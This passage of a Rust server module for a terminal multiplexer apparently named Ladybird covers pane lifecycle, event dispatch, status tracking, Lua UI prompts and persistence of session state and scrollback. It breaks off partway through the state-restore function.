//! The server: model, pane lifecycle, events, persistence and background tasks.

use crate::conn::ConnQueue;
use crate::layout;
use crate::luahost::{self, ConfigState, Host, LuaHandle};
use crate::pty::{self, PaneInner, PaneRt, Spawn};
use crate::term::{self, TermEvent};
use crate::{git, procinfo, shellint, upload};
use lb_proto::model::{
    Agent, Direction, Node, Pane, Session, Status, StatusSource, StatusState, Tab,
};
use lb_proto::{ErrorCode, RpcError, StateSnapshot};
use parking_lot::{Mutex, RwLock};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, OnceLock, Weak};
use std::time::{Duration, Instant};
use tokio::sync::{Notify, oneshot};

pub const SCROLLBACK_FILE_CAP: usize = 4 << 20;

pub use lb_common::time::now_s;

#[derive(Debug)]
pub struct ApiErr {
    pub code: ErrorCode,
    pub message: String,
}

impl ApiErr {
    pub fn bad(m: impl Into<String>) -> ApiErr {
        ApiErr {
            code: ErrorCode::BadRequest,
            message: m.into(),
        }
    }
    pub fn not_found(m: impl Into<String>) -> ApiErr {
        ApiErr {
            code: ErrorCode::NotFound,
            message: m.into(),
        }
    }
    pub fn conflict(m: impl Into<String>) -> ApiErr {
        ApiErr {
            code: ErrorCode::Conflict,
            message: m.into(),
        }
    }
    pub fn internal(m: impl Into<String>) -> ApiErr {
        ApiErr {
            code: ErrorCode::Internal,
            message: m.into(),
        }
    }
    pub fn to_rpc(&self) -> RpcError {
        RpcError {
            code: self.code,
            message: self.message.clone(),
        }
    }
}

pub type ApiResult<T> = Result<T, ApiErr>;

/// The persisted model (`state.json`).
#[derive(Clone, Debug, Default, Serialize, Deserialize)]
pub struct Model {
    #[serde(default)]
    pub version: u32,
    pub sessions: Vec<Session>,
    pub panes: BTreeMap<u32, Pane>,
    /// Panes running the default interactive shell (they close when the shell exits).
    #[serde(default)]
    pub shells: BTreeSet<u32>,
    pub next_session: u64,
    pub next_tab: u64,
    pub next_pane: u32,
    #[serde(default)]
    pub active_session: Option<String>,
    /// State format (workspace::STATE_SCHEMA; 0 = before v0.6).
    #[serde(default)]
    pub schema: u32,
    /// Per-pane restore behaviour from layouts (v0.6, workspace.rs).
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub restore: BTreeMap<u32, crate::workspace::PaneRestore>,
}

impl Model {
    pub fn snapshot(&self) -> StateSnapshot {
        StateSnapshot {
            sessions: self.sessions.clone(),
            panes: self
                .panes
                .values()
                .map(|p| (p.id.clone(), p.clone()))
                .collect(),
        }
    }

    /// Pane id or label → pane number.
    pub fn resolve(&self, target: &str) -> Option<u32> {
        if let Some(n) = lb_proto::model::pane_number(target)
            && self.panes.contains_key(&n)
        {
            return Some(n);
        }
        self.panes
            .values()
            .find(|p| p.label.as_deref() == Some(target))
            .and_then(|p| lb_proto::model::pane_number(&p.id))
    }

    /// (session index, tab index) holding a pane.
    pub fn locate(&self, pane_id: &str) -> Option<(usize, usize)> {
        for (si, s) in self.sessions.iter().enumerate() {
            for (ti, t) in s.tabs.iter().enumerate() {
                if layout::contains(&t.layout, pane_id) {
                    return Some((si, ti));
                }
            }
        }
        None
    }

    pub fn find_tab(&self, tab: &str) -> Option<(usize, usize)> {
        for (si, s) in self.sessions.iter().enumerate() {
            if let Some(ti) = s.tabs.iter().position(|t| t.id == tab) {
                return Some((si, ti));
            }
        }
        None
    }

    pub fn find_session(&self, s: &str) -> Option<usize> {
        self.sessions.iter().position(|x| x.id == s || x.name == s)
    }

    pub fn alloc_session(&mut self) -> String {
        self.next_session += 1;
        format!("s{}", self.next_session)
    }
    pub fn alloc_tab(&mut self) -> String {
        self.next_tab += 1;
        format!("t{}", self.next_tab)
    }
    pub fn alloc_pane(&mut self) -> u32 {
        self.next_pane += 1;
        self.next_pane
    }

    pub fn active_session_index(&self) -> Option<usize> {
        self.active_session
            .as_deref()
            .and_then(|s| self.find_session(s))
            .or(if self.sessions.is_empty() {
                None
            } else {
                Some(0)
            })
    }

    /// Remove a pane from the layout; drops empty tabs and sessions. Returns the removed pane meta.
    pub fn remove_pane(&mut self, num: u32) -> Option<Pane> {
        let id = format!("p{num}");
        if let Some((si, ti)) = self.locate(&id) {
            let s = &mut self.sessions[si];
            let tab = &mut s.tabs[ti];
            let before = layout::rects(&tab.layout)
                .into_iter()
                .find(|(p, _)| *p == id)
                .map(|(_, r)| r);
            let old = std::mem::replace(&mut tab.layout, layout::leaf(""));
            match layout::remove(old, &id) {
                Some(n) => {
                    tab.layout = n;
                    if tab.zoomed.as_deref() == Some(id.as_str()) {
                        tab.zoomed = None;
                    }
                    if tab.active_pane.as_deref() == Some(id.as_str()) || tab.active_pane.is_none()
                    {
                        tab.active_pane = before
                            .and_then(|r| {
                                layout::pane_at(&tab.layout, r.x + r.w / 2.0, r.y + r.h / 2.0)
                            })
                            .or_else(|| {
                                let mut v = Vec::new();
                                layout::leaves(&tab.layout, &mut v);
                                v.into_iter().next()
                            });
                    }
                }
                None => {
                    let tid = s.tabs.remove(ti).id;
                    if s.active_tab.as_deref() == Some(tid.as_str()) {
                        s.active_tab = s
                            .tabs
                            .get(ti.min(s.tabs.len().saturating_sub(1)))
                            .map(|t| t.id.clone());
                    }
                    if s.tabs.is_empty() {
                        let sid = self.sessions.remove(si).id;
                        if self.active_session.as_deref() == Some(sid.as_str()) {
                            self.active_session = self.sessions.first().map(|s| s.id.clone());
                        }
                    }
                }
            }
        }
        self.shells.remove(&num);
        self.panes.remove(&num)
    }
}

/// What a new pane should run.
#[derive(Clone, Debug, Default)]
pub struct NewPane {
    pub cwd: Option<String>,
    /// None = the default login shell.
    pub command: Option<Vec<String>>,
    pub env: Vec<(String, String)>,
    pub label: Option<String>,
    pub cols: u16,
    pub rows: u16,
}

pub struct Options {
    pub home: PathBuf,
    /// None = default port (falls back to any free port if taken); Some(0) = pick.
    pub port: Option<u16>,
    pub listen: String,
    pub no_restore: bool,
    /// Serve TLS (wss://) on the TCP port even on loopback. Always on for non-loopback `listen`.
    pub tls: bool,
}

impl Default for Options {
    /// The data dir from `$LADYBIRD_HOME` (or `~/.ladybird`), default port, loopback, no TLS.
    /// Callers set what they need and use `..Default::default()`, so new fields don't break them.
    fn default() -> Options {
        Options {
            home: crate::default_home(),
            port: None,
            listen: "127.0.0.1".into(),
            no_restore: false,
            tls: false,
        }
    }
}

pub struct Server {
    pub home: PathBuf,
    pub socket: PathBuf,
    pub token: String,
    pub started_at: u64,
    pub hostname: String,
    pub port: std::sync::atomic::AtomicU32,
    pub model: Mutex<Model>,
    pub panes: Mutex<HashMap<u32, Arc<PaneRt>>>,
    pub conns: Mutex<Vec<Arc<ConnQueue>>>,
    next_conn: AtomicU64,
    pub state_dirty: Notify,
    /// Write-ahead journal of the model (crash-only persistence).
    pub journal: Arc<crate::journal::Journal>,
    pub scroll_dirty: Notify,
    pub tick: Notify,
    pub ticker_idle: AtomicBool,
    pub config: RwLock<ConfigState>,
    pub lua: OnceLock<LuaHandle>,
    /// request id → (connection id, reply)
    pub ui_pending: Mutex<HashMap<String, (u64, oneshot::Sender<Value>)>>,
    next_ui: AtomicU64,
    pub uploads: upload::Uploads,
    pub git: OnceLock<git::GitWorker>,
    /// Command history store (history.rs); unset in unit tests that build a bare Server.
    pub history: OnceLock<Arc<crate::history::History>>,
    /// Share tokens, presence and input taps (share.rs).
    pub shares: crate::share::Shares,
    pub shutting: AtomicBool,
    pub shutdown: Notify,
    pub rt: tokio::runtime::Handle,
    last_osa: Mutex<Option<Instant>>,
    /// Attention settings (attention.rs, v0.6).
    pub attn: crate::attention::Shared,
}

impl Server {
    pub fn new(home: PathBuf, token: String, rt: tokio::runtime::Handle) -> Server {
        let journal = Arc::new(crate::journal::Journal::new(&home));
        Server {
            #[cfg(unix)]
            socket: home.join("ladybird.sock"),
            #[cfg(windows)]
            socket: std::path::PathBuf::from(crate::windows::pipe_name(&home)),
            uploads: upload::Uploads::new(home.join("uploads")),
            shares: crate::share::Shares::load(&home),
            home,
            token,
            started_at: now_s(),
            hostname: procinfo::hostname(),
            port: std::sync::atomic::AtomicU32::new(0),
            model: Mutex::new(Model {
                version: 1,
                schema: crate::workspace::STATE_SCHEMA,
                ..Default::default()
            }),
            panes: Mutex::new(HashMap::new()),
            conns: Mutex::new(Vec::new()),
            next_conn: AtomicU64::new(0),
            state_dirty: Notify::new(),
            journal,
            scroll_dirty: Notify::new(),
            tick: Notify::new(),
            ticker_idle: AtomicBool::new(true),
            config: RwLock::new(ConfigState::default()),
            lua: OnceLock::new(),
            ui_pending: Mutex::new(HashMap::new()),
            next_ui: AtomicU64::new(0),
            git: OnceLock::new(),
            history: OnceLock::new(),
            shutting: AtomicBool::new(false),
            shutdown: Notify::new(),
            rt,
            last_osa: Mutex::new(None),
            attn: Default::default(),
        }
    }

    pub fn new_conn(&self) -> Arc<ConnQueue> {
        let c = ConnQueue::new(self.next_conn.fetch_add(1, Ordering::Relaxed) + 1);
        self.conns.lock().push(c.clone());
        c
    }

    /// Connection gone: detach everything, cancel its UI prompts.
    pub fn drop_conn(&self, c: &Arc<ConnQueue>) {
        c.close();
        self.conns.lock().retain(|x| !Arc::ptr_eq(x, c));
        // Prompts shown on this connection are cancelled (Lua sees nil).
        self.ui_pending.lock().retain(|_, (cid, _)| *cid != c.id);
        let attached: Vec<u32> = c.attached.lock().drain().collect();
        for n in attached {
            if let Some(rt) = self.pane_rt(n) {
                rt.detach(c);
            }
        }
        self.shares.forget_conn(c.id);
    }

    pub fn conn_by_id(&self, id: u64) -> Option<Arc<ConnQueue>> {
        self.conns.lock().iter().find(|c| c.id == id).cloned()
    }

    pub fn pane_rt(&self, num: u32) -> Option<Arc<PaneRt>> {
        self.panes.lock().get(&num).cloned()
    }

    pub fn resolve(&self, target: &str) -> ApiResult<u32> {
        self.model
            .lock()
            .resolve(target)
            .ok_or_else(|| ApiErr::not_found(format!("no pane {target}")))
    }

    /// Model changed (call after releasing the model lock): coalesced `state.changed` + a
    /// journal commit (batched, see journal.rs).
    pub fn changed(&self) {
        self.state_dirty.notify_one();
        self.journal.note_change();
    }

    /// Default pane command: `settings.shell` (argv array) or `$SHELL -l`.
    pub fn default_command(&self) -> Vec<String> {
        let cfg = self.config.read();
        let from_cfg: Option<Vec<String>> =
            cfg.result.settings.get("shell").and_then(|v| match v {
                Value::Array(a) => a
                    .iter()
                    .map(|x| x.as_str().map(String::from))
                    .collect::<Option<Vec<_>>>(),
                Value::String(s) if !s.is_empty() => Some(vec![s.clone()]),
                _ => None,
            });
        from_cfg
            .filter(|v| !v.is_empty())
            .unwrap_or_else(pty::default_shell_argv)
    }

    fn setting_bool(&self, key: &str, default: bool) -> bool {
        self.config
            .read()
            .result
            .settings
            .get(key)
            .and_then(Value::as_bool)
            .unwrap_or(default)
    }

    // ---------- events ----------

    pub fn emit(&self, kind: &str, data: Value) {
        let targets: Vec<(Arc<ConnQueue>, Option<String>)> = self
            .conns
            .lock()
            .iter()
            .filter_map(|c| c.wants(kind).map(|f| (c.clone(), f.session)))
            .collect();
        if !targets.is_empty() {
            let msg: Arc<str> = json!({ "event": kind, "data": &data }).to_string().into();
            let mut pane_session: Option<Option<String>> = None;
            for (c, session) in targets {
                // Share-token connections get a filtered view, or nothing.
                if let Some(g) = c.grant.get() {
                    if let Some(m) = crate::share::scoped_event(self, g, kind, &data) {
                        c.push_json(m);
                    }
                    continue;
                }
                if let Some(want) = session
                    && kind != "state.changed"
                {
                    let ps = pane_session.get_or_insert_with(|| {
                        let m = self.model.lock();
                        data.get("pane")
                            .and_then(Value::as_str)
                            .and_then(|p| m.locate(p))
                            .map(|(si, _)| m.sessions[si].id.clone())
                    });
                    if let Some(ps) = ps
                        && *ps != want
                    {
                        continue;
                    }
                }
                c.push_json(msg.clone());
            }
        }
        if let Some(l) = self.lua.get()
            && l.wants(kind)
        {
            l.emit(kind, &data);
        }
    }

    pub fn notify(&self, pane: Option<&str>, title: &str, body: &str) {
        self.emit(
            "notify",
            json!({ "pane": pane, "title": title, "body": body }),
        );
        self.notify_fallback(title, body);
    }

    /// No GUI listening: silent native notification (macOS), at most one per 5 s. Only when
    /// the user opted in with `notifications = true` (off by default, docs/attention.md).
    fn notify_fallback(&self, title: &str, body: &str) {
        if !cfg!(target_os = "macos")
            || std::env::var_os("LADYBIRD_NO_OSASCRIPT").is_some()
            || !self.setting_bool("notifications", false)
        {
            return;
        }
        if self
            .conns
            .lock()
            .iter()
            .any(|c| c.wants("notify").is_some())
        {
            return;
        }
        {
            let mut last = self.last_osa.lock();
            if last.is_some_and(|t| t.elapsed() < Duration::from_secs(5)) {
                return;
            }
            *last = Some(Instant::now());
        }
        let esc = |s: &str| -> String {
            s.chars()
                .filter(|c| !c.is_control())
                .take(200)
                .collect::<String>()
                .replace('\\', "\\\\")
                .replace('"', "\\\"")
        };
        let script = format!(
            "display notification \"{}\" with title \"{}\"",
            esc(body),
            esc(title)
        );
        let child = std::process::Command::new("/usr/bin/osascript")
            .arg("-e")
            .arg(script)
            .stdin(std::process::Stdio::null())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn();
        if let Ok(mut c) = child {
            let _ = std::thread::Builder::new()
                .stack_size(32 * 1024)
                .spawn(move || c.wait());
        }
    }

    // ---------- pane lifecycle ----------

    /// Insert a pane into the model (caller places it in a layout). Returns its number.
    pub fn meta_pane(&self, m: &mut Model, spec: &NewPane, num: u32) -> ApiResult<Pane> {
        if let Some(l) = &spec.label
            && m.panes
                .values()
                .any(|p| p.label.as_deref() == Some(l.as_str()))
        {
            return Err(ApiErr::conflict(format!("label {l} is taken")));
        }
        let shell = spec.command.is_none();
        let command = spec
            .command
            .clone()
            .unwrap_or_else(|| self.default_command());
        let cwd = spec
            .cwd
            .clone()
            .filter(|c| Path::new(c).is_dir())
            .unwrap_or_else(pty::home_dir);
        let agent = term::detect_agent(&agent_cmdline(&command));
        let pane = Pane {
            id: format!("p{num}"),
            label: spec.label.clone().filter(|l| !l.is_empty()),
            title: default_title(&command),
            cwd,
            command,
            pid: None,
            cols: if spec.cols == 0 { 80 } else { spec.cols },
            rows: if spec.rows == 0 { 24 } else { spec.rows },
            status: Status {
                state: StatusState::Idle,
                reason: None,
                since: now_s(),
                source: StatusSource::Heuristic,
            },
            agent,
            exit_code: None,
            resume: None,
            created_at: now_s(),
            git: None,
            lineage: None,
            attention: Default::default(),
        };
        m.panes.insert(num, pane.clone());
        if shell {
            m.shells.insert(num);
        }
        Ok(pane)
    }

    /// Start the runtime of a pane already in the model. On failure the pane is removed.
    pub fn start_pane(
        self: &Arc<Self>,
        num: u32,
        env: Vec<(String, String)>,
        prelude: Option<&[u8]>,
    ) -> ApiResult<Pane> {
        let Some(pane) = self.model.lock().panes.get(&num).cloned() else {
            return Err(ApiErr::not_found("pane vanished"));
        };
        let rt = PaneRt::new(num, pane.cols, pane.rows, pane.agent.is_some());
        if let Err(e) = pty::spawn_parser(self, &rt) {
            self.model.lock().remove_pane(num);
            return Err(ApiErr::internal(format!("thread: {e}")));
        }
        if let Some(p) = prelude {
            rt.inject(p);
        }
        self.panes.lock().insert(num, rt.clone());
        match self.spawn_into(&rt, &pane.command, &pane.cwd, env, pane.cols, pane.rows) {
            Ok(pid) => {
                let mut m = self.model.lock();
                let out = m.panes.get_mut(&num).map(|p| {
                    p.pid = pid;
                    p.clone()
                });
                drop(m);
                if let Some(g) = self.git.get() {
                    g.request(&pane.id, &pane.cwd);
                }
                self.changed();
                out.ok_or_else(|| ApiErr::not_found("pane vanished"))
            }
            Err(e) => {
                self.panes.lock().remove(&num);
                self.model.lock().remove_pane(num);
                self.changed();
                Err(ApiErr::internal(format!("spawn failed: {e}")))
            }
        }
    }

    fn spawn_into(
        self: &Arc<Self>,
        rt: &Arc<PaneRt>,
        command: &[String],
        cwd: &str,
        mut env: Vec<(String, String)>,
        cols: u16,
        rows: u16,
    ) -> anyhow::Result<Option<u32>> {
        let mut argv = pty::resolve_argv(command.to_vec());
        // Only interactive shells get the integration (never `sh -c ...` or scripts).
        if pty::is_interactive_shell(&argv) && self.setting_bool("shell_integration", true) {
            let (a, e) = shellint::inject(&self.home, &argv, &|k| std::env::var(k).ok());
            argv = a;
            env.extend(e);
        }
        pty::start(
            self,
            rt,
            Spawn {
                argv,
                cwd,
                env,
                cols,
                rows,
            },
        )
    }

    /// Respawn the pane's command in place (keeps scrollback).
    pub fn restart_pane(
        self: &Arc<Self>,
        num: u32,
        command: Option<Vec<String>>,
    ) -> ApiResult<Pane> {
        let rt = self
            .pane_rt(num)
            .ok_or_else(|| ApiErr::not_found("no such pane"))?;
        rt.kill();
        let pane = {
            let mut m = self.model.lock();
            let p = m
                .panes
                .get_mut(&num)
                .ok_or_else(|| ApiErr::not_found("no such pane"))?;
            if let Some(c) = command {
                p.agent = term::detect_agent(&agent_cmdline(&c));
                p.command = c;
            }
            p.exit_code = None;
            p.status = Status {
                state: StatusState::Idle,
                reason: None,
                since: now_s(),
                source: StatusSource::Heuristic,
            };
            p.clone()
        };
        rt.inject(
            b"\r\n\x1b[2m\xe2\x94\x80\xe2\x94\x80 restarted \xe2\x94\x80\xe2\x94\x80\x1b[0m\r\n",
        );
        {
            let mut inner = rt.inner.lock();
            inner.tracker.on_restart();
            inner.tracker.set_agent(pane.agent.is_some());
            inner.attn.on_restart();
        }
        rt.wait_tx.send_modify(|w| {
            w.exit_code = None;
            w.state = StatusState::Idle;
            w.need = None;
        });
        crate::attention::with(self, &rt, |_| {});
        let pid = self
            .spawn_into(
                &rt,
                &pane.command,
                &pane.cwd,
                Vec::new(),
                pane.cols,
                pane.rows,
            )
            .map_err(|e| ApiErr::internal(format!("spawn failed: {e}")))?;
        let out = {
            let mut m = self.model.lock();
            m.panes.get_mut(&num).map(|p| {
                p.pid = pid;
                p.clone()
            })
        };
        self.changed();
        out.ok_or_else(|| ApiErr::not_found("pane vanished"))
    }

    /// Close a pane: kill its process, remove it from the layout.
    pub fn close_pane(&self, num: u32) -> bool {
        let removed = self.model.lock().remove_pane(num);
        if let Some(h) = self.history.get() {
            h.forget_pane(num);
        }
        let rt = self.panes.lock().remove(&num);
        if let Some(rt) = &rt {
            rt.kill();
            let subs: Vec<Arc<ConnQueue>> = rt.close();
            for c in subs {
                c.attached.lock().remove(&num);
                c.drop_pane(num);
            }
        }
        let _ = std::fs::remove_file(self.home.join("scrollback").join(format!("p{num}.bin")));
        if removed.is_some() || rt.is_some() {
            self.changed();
            true
        } else {
            false
        }
    }

    // ---------- status / term events ----------

    pub fn set_status(
        &self,
        num: u32,
        state: StatusState,
        reason: Option<String>,
        source: StatusSource,
    ) {
        let (id, status, previous) = {
            let mut m = self.model.lock();
            let Some(p) = m.panes.get_mut(&num) else {
                return;
            };
            if p.status.state == state && p.status.reason == reason {
                return;
            }
            let prev = p.status.clone();
            p.status = Status {
                state,
                reason,
                since: now_s(),
                source,
            };
            (p.id.clone(), p.status.clone(), prev)
        };
        if let Some(rt) = self.pane_rt(num) {
            rt.wait_tx.send_modify(|w| w.state = state);
        }
        self.emit(
            "pane.status",
            json!({ "pane": id, "status": status, "previous": previous }),
        );
        self.changed();
    }

    /// Publish a tracker state change (from output, ticks, markers, protocol).
    pub fn on_tracked(&self, rt: &Arc<PaneRt>, t: Tracked) {
        let (state, reason, source) = t;
        if state == StatusState::Working && source == StatusSource::Heuristic {
            self.check_foreground(rt);
        }
        if matches!(
            state,
            StatusState::Idle | StatusState::Done | StatusState::Failed
        ) {
            self.git_refresh(rt.num);
        }
        self.set_status(rt.num, state, reason, source);
    }

    /// Run `f` on the pane state; when it reports a tracker change, publish it.
    pub fn track(&self, rt: &Arc<PaneRt>, f: impl FnOnce(&mut PaneInner) -> bool) {
        let t = {
            let mut g = rt.inner.lock();
            let inner = &mut *g;
            f(inner).then(|| tracked(&inner.tracker))
        };
        if let Some(t) = t {
            self.on_tracked(rt, t);
        }
    }

    fn git_refresh(&self, num: u32) {
        if let Some(g) = self.git.get() {
            let cwd = self
                .model
                .lock()
                .panes
                .get(&num)
                .map(|p| (p.id.clone(), p.cwd.clone()));
            if let Some((id, cwd)) = cwd {
                g.request(&id, &cwd);
            }
        }
    }

    /// Detect an agent running in the foreground of a pane (e.g. `claude` started from a shell).
    fn check_foreground(&self, rt: &Arc<PaneRt>) {
        let Some(pid) = rt.foreground_pid() else {
            return;
        };
        let agent = procinfo::cmdline_of(pid).and_then(|c| term::detect_agent(&c));
        let changed = {
            let mut m = self.model.lock();
            let shell = m.shells.contains(&rt.num);
            match m.panes.get_mut(&rt.num) {
                // A pane started as an agent keeps its agent even if detection misses it.
                Some(p) if p.agent != agent && (agent.is_some() || shell) => {
                    p.agent = agent;
                    true
                }
                _ => false,
            }
        };
        if changed {
            rt.inner.lock().tracker.set_agent(agent.is_some());
            self.changed();
        }
    }

    pub fn on_term_event(&self, rt: &Arc<PaneRt>, ev: TermEvent) {
        let num = rt.num;
        let id = rt.id.as_str();
        match ev {
            TermEvent::Title(_) | TermEvent::ResetTitle if self.title_pinned(num) => {}
            TermEvent::Title(t) => {
                if self.update(num, |p| std::mem::replace(&mut p.title, t.clone()) != t) {
                    self.emit("pane.title", json!({ "pane": id, "title": t }));
                }
            }
            TermEvent::ResetTitle => {
                let mut t = String::new();
                if self.update(num, |p| {
                    t = default_title(&p.command);
                    std::mem::replace(&mut p.title, t.clone()) != t
                }) {
                    self.emit("pane.title", json!({ "pane": id, "title": t }));
                }
            }
            TermEvent::Cwd(c) => {
                if self.update(num, |p| std::mem::replace(&mut p.cwd, c.clone()) != c) {
                    self.emit("pane.cwd", json!({ "pane": id, "cwd": c }));
                    if let Some(g) = self.git.get() {
                        g.request(id, &c);
                    }
                }
            }
            TermEvent::Bell => {
                self.emit("pane.bell", json!({ "pane": id }));
            }
            TermEvent::Notify { title, body } => {
                self.notify(Some(id), &title, &body);
            }
            TermEvent::ClipboardSet(text) => {
                self.emit(
                    "clipboard",
                    json!({ "text": text, "origin_host": self.hostname }),
                );
            }
            // Tracker effects were applied by the parser; the status is published from there.
            TermEvent::Status { .. } => {}
            TermEvent::CommandStart { .. } => {
                if let Some(h) = self.history.get() {
                    h.on_command_start(self, rt);
                }
            }
            TermEvent::Resume(cmd) => {
                // OSC 7711 resume= is program output, so anything `cat`ed could set it; only the
                // program actually running may name itself (docs/SECURITY.md, "Resume").
                let fg = rt
                    .foreground_pid()
                    .and_then(crate::procinfo::cmdline_of)
                    .unwrap_or_default();
                let pane_cmd = self
                    .model
                    .lock()
                    .panes
                    .get(&num)
                    .map(|p| p.command.clone())
                    .unwrap_or_default();
                if !cmd.is_empty() && !resume_allowed(&cmd, &pane_cmd, &fg) {
                    crate::log(&format!(
                        "p{num}: ignored OSC 7711 resume for another program"
                    ));
                    return;
                }
                let v = if cmd.is_empty() { None } else { Some(cmd) };
                self.update(num, |p| std::mem::replace(&mut p.resume, v.clone()) != v);
            }
            TermEvent::Label(l) => {
                let v = if l.is_empty() { None } else { Some(l) };
                let mut m = self.model.lock();
                let taken = v.as_ref().is_some_and(|l| {
                    m.panes
                        .iter()
                        .any(|(n, p)| *n != num && p.label.as_deref() == Some(l.as_str()))
                });
                if !taken
                    && let Some(p) = m.panes.get_mut(&num)
                    && p.label != v
                {
                    p.label = v;
                    drop(m);
                    self.changed();
                }
            }
            TermEvent::CommandEnd { block, exit_code } => {
                if let Some(h) = self.history.get() {
                    h.on_command_end(self, rt, block, exit_code);
                }
                self.git_refresh(num);
            }
            TermEvent::Progress { .. } | TermEvent::Reply(_) => {}
        }
    }

    /// Mutate a pane; `f` returns whether something changed.
    /// A layout pinned this pane's title (OSC titles are ignored).
    fn title_pinned(&self, num: u32) -> bool {
        self.model
            .lock()
            .restore
            .get(&num)
            .is_some_and(|r| r.title.is_some())
    }

    fn update(&self, num: u32, f: impl FnOnce(&mut Pane) -> bool) -> bool {
        let changed = self
            .model
            .lock()
            .panes
            .get_mut(&num)
            .map(f)
            .unwrap_or(false);
        if changed {
            self.changed();
        }
        changed
    }

    pub fn on_git(&self, pane: &str, info: Option<lb_proto::model::GitInfo>) {
        let Some(num) = lb_proto::model::pane_number(pane) else {
            return;
        };
        self.update(num, |p| std::mem::replace(&mut p.git, info.clone()) != info);
    }

    pub fn on_exit(self: &Arc<Self>, rt: &Arc<PaneRt>, epoch: u64, code: i32) {
        if self.shutting.load(Ordering::SeqCst) || !rt.finish(epoch) {
            return;
        }
        let state = {
            let mut g = rt.inner.lock();
            g.attn.on_exit(code);
            g.tracker.on_exit(code)
        };
        let (id, auto_close) = {
            let mut m = self.model.lock();
            let auto = m.shells.contains(&rt.num);
            match m.panes.get_mut(&rt.num) {
                Some(p) => {
                    p.exit_code = Some(code);
                    p.pid = None;
                    (p.id.clone(), auto)
                }
                None => return,
            }
        };
        rt.wait_tx.send_modify(|w| {
            w.exit_code = Some(code);
            w.state = state;
        });
        let reason = (code != 0).then(|| format!("exit {code}"));
        self.set_status(rt.num, state, reason, StatusSource::Exit);
        self.emit("pane.exited", json!({ "pane": id, "exit_code": code }));
        crate::attention::with(self, rt, |_| {});
        self.changed();
        if auto_close {
            self.close_pane(rt.num);
        }
    }

    // ---------- Lua UI prompts ----------

    /// Ask the client on `conn` to pick / input something. Blocks the calling (Lua) thread.
    pub fn ui_request_blocking(&self, conn: Option<u64>, kind: &str, params: &Value) -> Value {
        let Some(c) = conn.and_then(|id| self.conn_by_id(id)) else {
            return Value::Null;
        };
        // Only an event-subscribed client (the GUI) can answer; `ui.request` is a direct reply
        // and ignores the kinds filter. A plain `lb do` connection never subscribes, so asking it
        // would only block the Lua thread until the timeout.
        if c.filter.lock().is_none() {
            return Value::Null;
        }
        let timeout = ui_timeout(params);
        let rid = format!("u{}", self.next_ui.fetch_add(1, Ordering::Relaxed) + 1);
        let (tx, rx) = oneshot::channel();
        self.ui_pending.lock().insert(rid.clone(), (c.id, tx));
        let mut data = json!({ "request_id": rid, "kind": kind, "title": params.get("title").cloned().unwrap_or(Value::Null) });
        if let Some(items) = params.get("items") {
            data["items"] = items.clone();
        }
        if let Some(ph) = params.get("placeholder") {
            data["placeholder"] = ph.clone();
        }
        c.push_json(
            json!({ "event": "ui.request", "data": data })
                .to_string()
                .into(),
        );
        let out = self.rt.block_on(async {
            tokio::select! {
                v = rx => v.unwrap_or(Value::Null),
                _ = tokio::time::sleep(timeout) => Value::Null,
            }
        });
        self.ui_pending.lock().remove(&rid);
        out
    }

    // ---------- persistence ----------

    /// Snapshot the model and start a fresh journal (shutdown).
    pub fn save_state(&self) -> std::io::Result<()> {
        self.journal.compact(&self.model)
    }

    /// Write scrollback snapshots of panes that changed (all panes when `all`).
    pub fn flush_scrollback(&self, all: bool) -> bool {
        let dir = self.home.join("scrollback");
        let rts: Vec<Arc<PaneRt>> = self.panes.lock().values().cloned().collect();
        let mut deferred = false;
        for rt in rts {
            if !all && !rt.flush_due() {
                deferred |= rt.dirty.load(Ordering::Relaxed);
                continue;
            }
            if !rt.dirty.swap(false, Ordering::Relaxed) && !all {
                continue;
            }
            let t = Instant::now();
            let snap = rt.snapshot_all();
            let data = trim_snapshot(&snap);
            let _ = std::fs::create_dir_all(&dir);
            let _ = write_atomic(&dir.join(format!("{}.bin", rt.id)), data, 0o600);
            drop(snap);
            rt.flushed(t.elapsed());
        }
        deferred
    }

    /// Rebuild sessions from the last snapshot plus the journal, and respawn panes.
    pub fn restore(self: &Arc<Self>) {
        let Some(loaded) = crate::journal::load(&self.home) else {
            return;
        };
        self.journal.set_loaded_gen(loaded.generation);
        let mut model = loaded.model;
        if model.schema > crate::workspace::STATE_SCHEMA {
            crate::log(&format!(
                "state.json schema {} is newer than this server's {}; unknown fields are dropped",
                model.schema,
                crate::workspace::STATE_SCHEMA
            ));
        }
        model.schema = crate::workspace::STATE_SCHEMA;
        // Repair layouts and drop dangling references.
        for s in &mut model.sessions {
            for t in &mut s.tabs {
                let mut l = layout::sanitize(t.layout.clone());
                let mut ids = Vec::new();
                if let Some(n) = &l {
                    layout::leaves(n, &mut ids);
                }
                for id in ids {
                    let known = lb_proto::model::pane_number(&id)
                        .is_some_and(|n| model.panes.contains_key(&n));
                    if !known {
                        l = l.and_then(|n| layout::remove(n, &id));
                    }
                }
                t.layout = l.unwrap_or_else(|| layout::leaf(""));
            }
            s.tabs
                .retain(|t| !matches!(&t.layout, Node::Pane { pane } if pane.is_empty()));
            for t in &mut s.tabs {
                if !t
                    .active_pane
                    .as_ref()
                    .is_some_and(|p| layout::contains(&t.layout, p))
                {
                    let mut v = Vec::new();
                    layout::leaves(&t.layout, &mut v);
                    t.active_pane = v.into_iter().next();
                }
                if t.zoomed
                    .as_ref()
                    .is_some_and(|p| !layout::contains(&t.layout, p))
                {
                    t.zoomed = None;
                }
            }
            if !s
                .active_tab
                .as_ref()
                .is_some_and(|a| s.tabs.iter().any(|t| &t.id == a))
            {
                s.active_tab = s.tabs.first().map(|t| t.id.clone());
            }
        }
        model.sessions.retain(|s| !s.tabs.is_empty());
        let live: Vec<u32> = model
            .panes
            .keys()
            .copied()
            .filter(|n| model.locate(&format!("p{n}")).is_some())
            .collect();
        model.panes.retain(|n, _| live.contains(n));
        model.shells.retain(|n| live.contains(n));
        model.restore.retain(|n, _| live.contains(n));
        for n in &live {
            model.next_pane = model.next_pane.max(*n);
        }
        let rules = self.config.read().resume_rules.clone();
        // (pane, prelude hint, env)
        type Plan = (u32, Vec<u8>, Vec<(String, String)>);
        let mut plans: Vec<Plan> = Vec::new();
        for (&num, p) in model.panes.iter_mut() {
            let shell = model.shells.contains(&num) || pty::is_interactive_shell(&p.command);
            let mut hint = Vec::new();
            let mut env = Vec::new();
            if !shell {
